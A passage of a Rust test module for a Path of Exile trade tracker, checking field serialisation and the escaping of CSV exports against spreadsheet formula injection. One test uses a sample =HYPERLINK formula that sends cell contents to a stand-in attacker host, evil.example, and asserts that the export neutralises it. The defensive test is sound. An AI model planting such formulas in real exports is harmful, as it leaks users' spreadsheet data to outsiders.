            ("present", serde_json::json!(["Buyer"])),
            ("ignored", serde_json::json!(["Spammer"])),
            ("ignored_whispers", serde_json::json!(3)),
            ("auto_dismiss_on_leave", serde_json::json!(true)),
            ("area_id", serde_json::json!("HideoutCelestial")),
            ("awaiting_name", serde_json::json!(true)),
            ("hideout_visits", serde_json::json!({"HideoutCelestial": 4, "HideoutCoastal": 1})),
            ("home_hideout", serde_json::json!("HideoutCelestial")),
            ("trading", serde_json::json!(1)),
        ] {
            full[field] = value;
        }
        let empty = serde_json::to_value(TradeTracker::new()).unwrap();
        for (field, value) in full.as_object().unwrap() {
            assert_ne!(*value, empty[field], "{field} is left at its default, so the test says nothing about it");
        }
        let t: TradeTracker = serde_json::from_value(full.clone()).unwrap();
        assert_eq!(t.history().len(), 1);
        full["history"] = serde_json::json!([]);
        assert_eq!(serde_json::to_value(t.without_history()).unwrap(), full);
    }

    #[test]
    fn whispered_formulas_are_not_run_by_spreadsheets() {
        let trade = |item: &str| CompletedTrade {
            time: LogTime::new(2024, 12, 7, 12, 1, 5),
            game: Game::Poe1,
            direction: TradeDirection::Incoming,
            player: "@Buyer".into(),
            item: item.into(),
            item_amount: None,
            price_amount: Some(15.0),
            price_currency: Some("chaos".into()),
            league: Some("Standard".into()),
            duration_secs: 1,
        };
        let csv = to_csv(&[trade("=HYPERLINK(\"http://evil.example/?\"&A1,\"Click\")"), trade("-5"), trade("\tTab")]);
        let lines: Vec<&str> = csv.lines().collect();
        assert_eq!(lines[1], "2024/12/07 12:01:05,poe1,sold,'@Buyer,\"'=HYPERLINK(\"\"http://evil.example/?\"\"&A1,\"\"Click\"\")\",,15,chaos,Standard,1");
        // A plain negative number is left alone.
        assert!(lines[2].contains(",-5,"), "{}", lines[2]);
        assert!(lines[3].contains(",'\tTab,"), "{:?}", lines[3]);
    }
}
